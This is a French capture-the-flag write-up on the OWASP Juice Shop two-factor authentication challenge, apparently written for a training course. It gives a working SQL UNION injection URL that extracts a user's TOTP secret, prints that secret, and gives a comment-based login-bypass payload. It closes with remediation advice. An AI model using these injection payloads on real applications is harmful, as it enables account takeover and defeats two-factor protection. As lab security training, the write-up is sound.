# Two Factor Authentication

## 1) Méthodologie :

### Etapes suivies :

1- Grâce au challenge "User Credentials", on sait que l'utilisateur `wurstbrot@juice-sh.op` existe dans la base de données.

2- On réutilise l'injection SQL UNION sur l'endpoint de recherche, mais cette fois en remplaçant la colonne `role` par `totpsecret` pour exfiltrer la clé secrète TOTP de l'utilisateur. Après avoir testé plusieurs noms de colonnes (totp, totpkeys...), c'est `totpsecret` qui fonctionne :
```txt
https://ctf.juice.cyber.epitest.eu/rest/products/search?q=')) UNION SELECT id,email,password,totpsecret,NULL,NULL,NULL,NULL,NULL FROM Users--
```

![key wurstbrot](images/Key_wurstbrot.png)

3- On récupère la clé TOTP de wurstbrot :
```txt
IFTXE3SPOEYVURT2MRYGI52TKJ4HC3KH
```

4- On ajoute cette clé dans **Google Authenticator** sur son téléphone pour générer les codes TOTP.

5- On se connecte au compte de wurstbrot en utilisant l'injection SQL pour bypass le mot de passe :
```txt
wurstbrot@juice-sh.op'--
```

6- Le site nous demande le code d'authentification à deux facteurs (A2F). On entre le code généré par Google Authenticator.

![TOTP wurstbrot](images/wurstbrot_TOTP.jpeg)

7- Cela va ensuite nous afficher le challenge réussi dans la page du Juice Shop

### Tools used :

- Navigateur web, SQL, Google Authenticator

## 2) Vulnerabilities :

### Name :

- Injection SQL (CWE-89)
- Exposition de secrets cryptographiques (CWE-312)

### Composants affectés :

- Endpoint de recherche produits (/rest/products/search) vulnérable à l'injection SQL

- Clé secrète TOTP stockée en clair dans la base de données (colonne totpsecret)

- Système d'authentification vulnérable à l'injection SQL

### Criticité :

- Critique

## 3) Risques :

Cette vulnérabilité permet à un attaquant de contourner l'authentification à deux facteurs en exfiltrant la clé TOTP via injection SQL

Les impacts possibles incluent :

- Contournement complet de l'A2F, rendant cette protection inutile

- Accès aux comptes protégés par double authentification

- Exfiltration de secrets cryptographiques stockés en clair

## 4) Actions :

- Corriger l'injection SQL sur l'endpoint de recherche (requêtes paramétrées)

- Chiffrer les clés TOTP en base de données plutôt que de les stocker en clair

- Ne pas concaténer les entrées utilisateurs dans les requêtes SQL d'authentification
